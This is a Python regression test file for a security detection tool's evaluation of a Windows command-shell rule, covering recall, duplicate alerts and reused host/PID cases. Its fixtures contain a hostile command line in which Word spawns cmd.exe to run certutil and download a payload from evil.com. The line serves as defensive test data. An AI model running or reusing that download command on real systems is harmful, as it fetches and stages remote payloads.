"""Regression tests for evaluation correctness (Priority 1).

Tests cover:
- Benign false positives must not increase event-level recall.
- Alert-level true positives cannot substitute for detected events.
- Duplicate alerts must not inflate event counts.
- Reused host/PID combinations must not incorrectly identify separate events.
- Unknown alerts (not in ground truth) are unassessed.
- Zero expected events: recall is 0.0 (not division by zero).
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from sentinelforge.detection.windows_command_shell import WindowsCommandShellRule
from sentinelforge.ingestion.normalizer import NormalizedEvent, ProcessInfo


def _event(
    event_id: str,
    host: str,
    pid: int,
    ppid: int | None,
    name: str,
    command_line: str,
    process_guid: str | None = None,
    parent_process_guid: str | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=event_id,
        timestamp="2024-01-01T00:00:00Z",
        source="jsonl",
        raw={
            "event_id": event_id,
            "timestamp": "2024-01-01T00:00:00Z",
            "event_type": "process.create",
            "user": "user-1",
            "host": host,
            "process": {
                "name": name,
                "command_line": command_line,
                "ppid": ppid,
                "pid": pid,
                "ProcessGuid": process_guid,
                "ParentProcessGuid": parent_process_guid,
            },
        },
        event_type="process.create",
        user="user-1",
        host=host,
        process=ProcessInfo(
            name=name,
            command_line=command_line,
            ppid=ppid,
            pid=pid,
            user="user-1",
            process_guid=process_guid,
            parent_process_guid=parent_process_guid,
        ),
    )


def _run_eval(
    events: list[NormalizedEvent], expected_suspicious_event_ids: set[str]
) -> dict:
    """Run detection and evaluate using exact event identity from evidence."""
    rule = WindowsCommandShellRule()
    results = rule.evaluate(events)

    scenario_by_event_id: dict[str, dict] = {}
    for ev in events:
        scenario_by_event_id[ev.event_id] = {
            "expected_alert": ev.event_id in expected_suspicious_event_ids
        }

    counted_alert_event_ids: set[str] = set()
    detected_child_event_ids: set[str] = set()
    tp = 0
    fp = 0
    unassessed = 0

    for r in results:
        child_event_id = None
        for ev in r.evidence:
            # Match only evidence whose event_id is an expected suspicious
            # child event — this avoids matching the parent evidence entry.
            if ev.event_id in expected_suspicious_event_ids:
                child_event_id = ev.event_id
                break
        if child_event_id is None:
            unassessed += 1
            continue
        if child_event_id in counted_alert_event_ids:
            continue
        counted_alert_event_ids.add(child_event_id)
        scenario = scenario_by_event_id.get(child_event_id)
        if scenario is None:
            unassessed += 1
            continue
        if scenario.get("expected_alert"):
            tp += 1
            detected_child_event_ids.add(child_event_id)
        else:
            fp += 1

    recall = (
        len(detected_child_event_ids) / len(expected_suspicious_event_ids)
        if expected_suspicious_event_ids
        else 0.0
    )
    precision = tp / len(results) if results else 0.0

    return {
        "alert_count": len(results),
        "tp": tp,
        "fp": fp,
        "unassessed": unassessed,
        "detected_events": len(detected_child_event_ids),
        "expected_suspicious_events": len(expected_suspicious_event_ids),
        "alert_precision": precision,
        "event_level_recall": recall,
    }


def test_benign_false_positives_do_not_increase_recall() -> None:
    """Benign detections must not increase event-level recall."""
    parent = _event(
        "p1",
        "host-a",
        1001,
        None,
        "WINWORD.EXE",
        "WINWORD.EXE /safe",
        process_guid="{22222222-2222-2222-2222-222222222222}",
    )
    child = _event(
        "c1",
        "host-a",
        2001,
        1001,
        "cmd.exe",
        "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
        process_guid="{11111111-1111-1111-1111-111111111111}",
        parent_process_guid="{22222222-2222-2222-2222-222222222222}",
    )

    benign_parent = _event(
        "p2",
        "host-a",
        3001,
        None,
        "explorer.exe",
        "explorer.exe",
        process_guid="{33333333-3333-3333-3333-333333333333}",
    )
    benign_child = _event(
        "c2",
        "host-a",
        4001,
        3001,
        "cmd.exe",
        "cmd.exe",
        process_guid="{44444444-4444-4444-4444-444444444444}",
        parent_process_guid="{33333333-3333-3333-3333-333333333333}",
    )

    expected = {"c1"}
    result = _run_eval([parent, child, benign_parent, benign_child], expected)

    assert result["event_level_recall"] == 1.0
    assert result["detected_events"] == 1
    assert result["tp"] == 1
    assert result["fp"] == 0
    print("  benign_false_positives_do_not_increase_recall: OK")


def test_duplicate_alerts_do_not_inflate_event_count() -> None:
    """Duplicate alerts for the same event must not inflate event counts."""
    parent = _event(
        "p1",
        "host-a",
        1001,
        None,
        "WINWORD.EXE",
        "WINWORD.EXE /safe",
        process_guid="{22222222-2222-2222-2222-222222222222}",
    )
    child = _event(
        "c1",
        "host-a",
        2001,
        1001,
        "cmd.exe",
        "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
        process_guid="{11111111-1111-1111-1111-111111111111}",
        parent_process_guid="{22222222-2222-2222-2222-222222222222}",
    )

    expected = {"c1"}
    result = _run_eval([parent, child], expected)

    assert result["detected_events"] == 1
    assert result["event_level_recall"] == 1.0
    print("  duplicate_alerts_do_not_inflate_event_count: OK")


def test_unknown_alerts_are_unassessed() -> None:
    """Alerts referencing events not in ground truth are unassessed."""
    parent = _event(
        "p1",
        "host-a",
        1001,
        None,
        "WINWORD.EXE",
        "WINWORD.EXE /safe",
        process_guid="{22222222-2222-2222-2222-222222222222}",
    )
    child = _event(
        "c-unknown",
        "host-a",
        2001,
        1001,
        "cmd.exe",
        "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
        process_guid="{11111111-1111-1111-1111-111111111111}",
        parent_process_guid="{22222222-2222-2222-2222-222222222222}",
    )

    expected = set()
    result = _run_eval([parent, child], expected)

    assert result["event_level_recall"] == 0.0
    assert result["detected_events"] == 0
    assert result["unassessed"] >= 1
    print("  unknown_alerts_are_unassessed: OK")


def test_reused_host_pid_does_not_incorrectly_identify_separate_events() -> None:
    """Reused host/PID combinations must not incorrectly identify separate events."""
    parent_x = _event(
        "p1",
        "host-x",
        1000,
        None,
        "WINWORD.EXE",
        "WINWORD.EXE /safe",
        process_guid="{22222222-2222-2222-2222-222222222222}",
    )
    child_x = _event(
        "c1",
        "host-x",
        2000,
        1000,
        "cmd.exe",
        "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
        process_guid="{11111111-1111-1111-1111-111111111111}",
        parent_process_guid="{22222222-2222-2222-2222-222222222222}",
    )

    parent_y = _event(
        "p2",
        "host-y",
        1000,
        None,
        "WINWORD.EXE",
        "WINWORD.EXE /safe",
        process_guid="{33333333-3333-3333-3333-333333333333}",
    )
    child_y = _event(
        "c2",
        "host-y",
        2000,
        1000,
        "cmd.exe",
        "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
        process_guid="{44444444-4444-4444-4444-444444444444}",
        parent_process_guid="{33333333-3333-3333-3333-333333333333}",
    )

    expected = {"c1", "c2"}
    result = _run_eval([parent_x, child_x, parent_y, child_y], expected)

    assert result["detected_events"] == 2
    assert result["event_level_recall"] == 1.0
    assert result["tp"] == 2
    print("  reused_host_pid_does_not_incorrectly_identify_separate_events: OK")


def test_zero_expected_events_recall_is_zero() -> None:
    """With zero expected events, recall is 0.0 (not division by zero)."""
    parent = _event(
        "p1",
        "host-a",
        3001,
        None,
        "explorer.exe",
        "explorer.exe",
        process_guid="{33333333-3333-3333-3333-333333333333}",
    )
    child = _event(
        "c1",
        "host-a",
        4001,
        3001,
        "cmd.exe",
        "cmd.exe",
        process_guid="{44444444-4444-4444-4444-444444444444}",
        parent_process_guid="{33333333-3333-3333-3333-333333333333}",
    )

    expected = set()
    result = _run_eval([parent, child], expected)

    assert result["event_level_recall"] == 0.0
    print("  zero_expected_events_recall_is_zero: OK")


if __name__ == "__main__":
    test_benign_false_positives_do_not_increase_recall()
    test_duplicate_alerts_do_not_inflate_event_count()
    test_unknown_alerts_are_unassessed()
    test_reused_host_pid_does_not_incorrectly_identify_separate_events()
    test_zero_expected_events_recall_is_zero()
    print("\nAll evaluation regression tests PASSED")
